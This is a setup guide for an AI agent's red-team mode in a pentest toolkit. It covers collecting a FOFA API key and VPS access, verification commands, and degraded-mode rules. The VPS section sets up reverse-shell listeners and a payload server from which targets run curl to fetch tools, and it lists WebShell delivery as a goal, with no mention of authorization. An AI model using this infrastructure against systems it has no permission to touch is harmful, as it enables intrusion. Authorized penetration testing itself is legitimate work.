---
name: redteam-setup
description: First-run guide: prompts for FOFA_KEY and VPS access, verifies the channels work, and states the degraded-mode rules (the toolchain comes from the toolkit attachments on demand)
whenToUse: The first time a user uses red-team mode; when preflight reports env_ok=false / tools_ok=false; or when the user says "the environment is not set up" or "install the tools"
role: plan
enabled: true
---

# First-run guide (set the whole environment up in one pass)

**Trigger conditions** (run this skill when any holds; do not skip it):
- `preflight` returns `env_ok=false` or `tools_ok=false`;
- `preflight`'s `env_issues` lists a missing environment variable, or `tools_missing` lists a binary this machine does not have;
- the user enters red-team mode for the first time, or explicitly says the environment/tools are not set up.

**Core principle**: **say everything at once, ask for everything in one go**. Do not drip-feed requests for things from the user — that is the only reason this guide exists.

## 1. This package ships skills, not tool binaries

keeygeen-workbench is **rules + skills + a fact base**; it **distributes no pentest binary** (nmap / nuclei / fscan /
gogo / frp / chisel / suo5 / sqlmap / Behinder / Godzilla are all absent).

- **What this machine already has**: listed in `preflight`'s `tools_found`; use it directly;
- **What it lacks**: listed in `preflight`'s `tools_missing`; the **user** installs those per section 3 below;
- **Installing nothing is also viable**: the recon/detection skills that ship with the package (`fofa-recon` / `active-scan` /
  `nuclei-scan` / `web-fingerprint` / `dir-bruteforce`, etc.) can still start the work; you just cannot reach results that require landing on a host.

> **Red line**: this package **never downloads or installs any security tool for the user**. When something is needed, say exactly where to get it; the user fetches it and runs it.

## 2. What to ask the user for (list it once, state the "why" and the "where")

| What | Why it is required | Where it goes | If missing |
| --- | --- | --- | --- |
| **FOFA_KEY** | asset mapping (`fofa-recon`) depends on it to lay out the organisation's internet surface; without it only crt.sh + subdomain enumeration remain, and **edge and unfiled assets are missed in volume** | the environment variable `FOFA_KEY`, or `$DSH_HOME/.env` (the script writes it) | mapping capability degrades: assets found incompletely → all four later stages suffer |
| **VPS access** (`user@ip` + private key path) | a reverse shell must land on a **publicly reachable host you control**; payload delivery and tunnel relaying depend on it too | `REDTEAM_VPS_HOST` (`user@host`) / `REDTEAM_VPS_KEY` (key path, default `$DSH_HOME/redteam/toolkit/vps/id_rsa`) | no server privilege, no payload delivery, no internal access |
| (optional) mapping-platform keys | Quake / Hunter / ZoomEye differ substantially from FOFA; cross-checking finds more assets | environment variables, as needed | one fewer cross-check route |
| (optional) permission to apt install | fill in system tools | the user runs `sudo apt install …` themselves | the related skills degrade |

**Wording requirement**: after listing, **wait for the user to fill the gaps**. Do not paper over it with "I will start on the degraded plan" — unless the user explicitly says to work with what is there.

**Note**: the user's keys **must not go into the repository, into the report, or into a `chain_add` `tool` field**.
Write them into `$DSH_HOME/.env` (the script already `chmod 600`s it).

### How to get FOFA_KEY (be able to guide the user)
1. Log in to <https://fofa.info> → avatar at top right → **personal centre → API Key**;
2. Personal-tier limits: 10,000 queries/month, 1 request per second (**both the script and the skill are rate-limited to 1/s; do not raise it** — exceeding it trips a 45012 ban);
3. Self-test once obtained: `curl -s "https://fofa.info/api/v1/info/my?key=<KEY>"` — `"error":false` means it works.

### How to prepare the VPS (be able to guide the user)
- A **publicly reachable** Linux VPS (1 core / 1 GB is enough), with the security group allowing: `22` (SSH), `9000-9999` (reverse-shell listener range), `9100` (payload distribution);
- Generate/place the SSH private key at `$DSH_HOME/redteam/toolkit/vps/id_rsa`, permissions must be `chmod 600`;
- Confirm connectivity: `ssh -i <key> <user>@<ip> 'echo ok'`;
- **Payload distribution service**: a `~/payload` directory on the VPS + `python3 -m http.server 9100` (kept alive in tmux),
  so the target can `curl http://<ip>:9100/fscan` and pull tools directly.

## 3. Verification after configuring (the guide only succeeded once this is done)

Test each item for real; **do not just check that the file exists**:

```bash
# 1) FOFA key works
curl -s "https://fofa.info/api/v1/info/my?key=$FOFA_KEY" | grep -o '"error":[a-z]*'

# 2) VPS reachable (whether the payload service is running is the toolkit's own health-check job)
ssh -i $DSH_HOME/redteam/toolkit/vps/id_rsa -o BatchMode=yes <user>@<ip> 'echo ok'

# 3) the skill registry is visible
#    re-check with preflight and see which skills are actually in the available list
```

> Health-checking tool binaries and the nuclei template library is `preflight`'s `tools_found` / `tools_missing` job (see section 1).
## 4. Last step: re-check

After filling the gaps, **run `preflight` again** and confirm `env_ok=true` / `tools_ok=true` (or that only items the user explicitly accepted as degraded remain).
Report the final verdict to the user in three lines: "what works / what is missing / what the gap costs".

**After editing `$DSH_HOME/.env`, dsh web must be restarted**, or the running process cannot see the new environment variables —
state this explicitly to the user (the agent cannot restart it for them).

## 5. When the user simply will not provide something (degraded-mode rules)

| Missing | Degraded plan | Limitation that must be stated |
| --- | --- | --- |
| FOFA_KEY | crt.sh certificate transparency + `passive-recon` + `recon-pipeline` (subfinder/ksubdomain/dnsx) + search engines and registration records | **asset collection is incomplete**; unfiled/edge assets are missed |
| VPS | only results that need no landing (account privilege, data, unauthenticated access, WebShell delivery) | **no server privilege, no internal access**; `boundary`/`internal`/`central-system` results are essentially out of reach |
| System tools (nuclei, etc.) | the substitutes in the toolkit (httpx/subfinder are still there) | vulnerability discovery is sharply reduced; Nday detection is essentially dead |
| Nothing at all | purely passive reconnaissance and asset triage | state plainly to the user that "only the reconnaissance stage is possible this time" |

**The degradation decision goes into the report**: the user needs to know the conditions this run worked under.
